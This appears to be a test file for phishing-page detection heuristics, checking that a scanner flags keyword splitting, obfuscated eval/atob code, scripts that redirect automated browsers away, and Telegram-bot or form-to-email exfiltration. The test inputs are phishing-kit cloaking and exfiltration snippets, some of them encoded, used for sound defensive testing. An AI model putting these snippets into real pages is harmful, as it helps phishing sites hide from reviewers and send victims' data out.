import assert from 'node:assert/strict';
import { test } from 'node:test';
import { analyzeScript, findKeywords, findKeywordsOutside, findPhrases, normalizeText } from '../src/shared/heuristics.ts';

test('normalizeText removes zero-width characters used to split keywords', () => {
  assert.equal(normalizeText('Mi\u200bcro\u200dsoft  Sign\nIn'), 'microsoft sign in');
});

test('findKeywords matches whole words only', () => {
  assert.deepEqual(findKeywords('Sign in to Office 365', ['office 365', 'outlook']), ['office 365']);
  assert.deepEqual(findKeywords('outlookish', ['outlook']), []);
});

test('findKeywordsOutside ignores a name that is only in buttons', () => {
  const words = ['microsoft', 'office 365'];
  const find = (text: string, ...buttons: string[]) => findKeywordsOutside(text, buttons, words);
  assert.deepEqual(find('Log in or continue with Microsoft', 'continue with microsoft'), []);
  assert.deepEqual(find('Microsoft Microsoft', 'microsoft', 'microsoft'), []);
  assert.deepEqual(find('Microsoft Log in with Microsoft', 'log in with microsoft'), ['microsoft']);
  assert.deepEqual(find('Microsoft login Microsoft', 'microsoft'), ['microsoft']);
  // Buttons without the name cannot cut it out of a heading.
  assert.deepEqual(find('Office 365 and Microsoft', 'office', 'm', 'and', 'micro'), words);
});

test('findPhrases is case insensitive', () => {
  assert.deepEqual(findPhrases('Your SESSION HAS EXPIRED, please log in', ['your session has expired']), [
    'your session has expired',
  ]);
});

test('code made unreadable is noticed in the page, not in files', () => {
  const names = `var ${Array.from({ length: 20 }, (_, i) => `_0x${(0x1a2b + i).toString(16)}`).join('=1,')}=1;`;
  const letters = `var s="${'\\x61\\u0062'.repeat(25)}";`;
  for (const code of [names, letters]) {
    assert.equal(analyzeScript(code).obfuscated, true, code);
    assert.equal(analyzeScript(code, false).obfuscated, false, 'captchas and tag managers look like this');
  }
  for (const code of [
    'function add(a, b) { return a + b; }\nconsole.log(add(1, 2));',
    `var data = "${'\\x22\\x3c\\u0026'.repeat(100)}";`, // data with its quotes escaped
    'var _0x1a2b = 1;',
  ]) {
    assert.equal(analyzeScript(code).obfuscated, false, code);
  }
});

test('code that decodes a text and runs it is noticed everywhere', () => {
  const obfuscated = (code: string) => analyzeScript(code, false).obfuscated;
  for (const code of [
    'eval(atob("YWxlcnQoMSk="))',
    'new Function(window.atob(p))()',
    'var p = atob("YWxlcnQoMSk="); eval(p)',
    'eval(String.fromCharCode(97, 98))',
    `document.write(unescape("${'%3C'.repeat(200)}"))`,
  ]) {
    assert.equal(obfuscated(code), true, code);
  }
  for (const code of [
    'var user = JSON.parse(atob(token)); eval(other)',
    // The old snippet of Google Analytics.
    `document.write(unescape("%3Cscript src='" + host + "google-analytics.com/ga.js' type='text/javascript'%3E%3C/script%3E"));`,
    'name = decodeURIComponent(cookie); setTimeout(run, 100)',
  ]) {
    assert.equal(obfuscated(code), false, code);
  }
});

test('a script that sends robots away hides the page, one that only looks for them does not', () => {
  const hides = (code: string) => analyzeScript(code).cloaking;
  const kit = 'if (navigator.webdriver) location.href = "https://news.invalid"';
  for (const code of [
    kit,
    'if(navigator.webdriver||window.callPhantom||window._phantom){window.location="about:blank"}',
    'if (/HeadlessChrome/.test(navigator.userAgent)) { window.close(); }',
    'navigator["webdriver"] && window["location"]["replace"](u)',
    'if (navigator.webdriver) location.replace("/404")',
    // Written in a way that hides the words.
    'if (navigator["\\x77ebdriver"]) window["\\x6cocation"]["\\u0068ref"] = u',
    `document.write(unescape("${kit.replace(/[a-z]/g, (c) => `%${c.charCodeAt(0).toString(16)}`)}"))`,
    `eval(atob("${btoa(`/* ${'x'.repeat(40)} */ ${kit}`)}"))`,
  ]) {
    assert.equal(hides(code), true, code);
  }
  for (const code of [
    'location.href = "https://news.invalid"',
    'stats.bot = navigator.webdriver; send(stats)',
    'if (navigator.webdriver && location.href === start) stats.bot = true',
    `if (navigator.webdriver) stats.bot = true; ${'work(); '.repeat(40)} location.href = next`,
    'var icon = "' + 'A'.repeat(200) + '"',
  ]) {
    assert.equal(hides(code), false, code);
  }
});

test('services that receive a form or locate the visitor are reported', () => {
  const r = analyzeScript('fetch("https://ipapi.co/json"); form.action = "https://formspree.io/f/x"');
  assert.deepEqual(r.exfiltration, ['ip geolocation', 'form-to-email service']);
});

test('a script that writes to a Telegram bot is noticed, an example in a help text is not', () => {
  const writes = (code: string) => analyzeScript(code).exfiltration.includes('telegram bot');
  const kit = 'fetch("https://api.telegram.org/bot123456:abc/sendMessage")';
  for (const code of [
    kit,
    'fetch("https://api.telegram.org/bot" + token + "/sendMessage")',
    'fetch(`https://api.telegram.org/bot${token}/sendMessage`)',
    '"https://api.telegram.org/bot".concat(e, "/sendMessage")',
    `eval(atob("${btoa(`${kit}; ${'next(); '.repeat(8)}`)}"))`,
  ]) {
    assert.equal(writes(code), true, code);
  }
  for (const code of [
    'help = "Use https://api.telegram.org/bot<token>/sendMessage"',
    'help = "Use https://api.telegram.org/botYOUR_TOKEN/getUpdates"',
    'help = "https://discord.com/api/webhooks/<webhook-id>/<webhook-token>"',
    'link = "https://core.telegram.org/bots/api"',
  ]) {
    assert.equal(writes(code), false, code);
  }
});
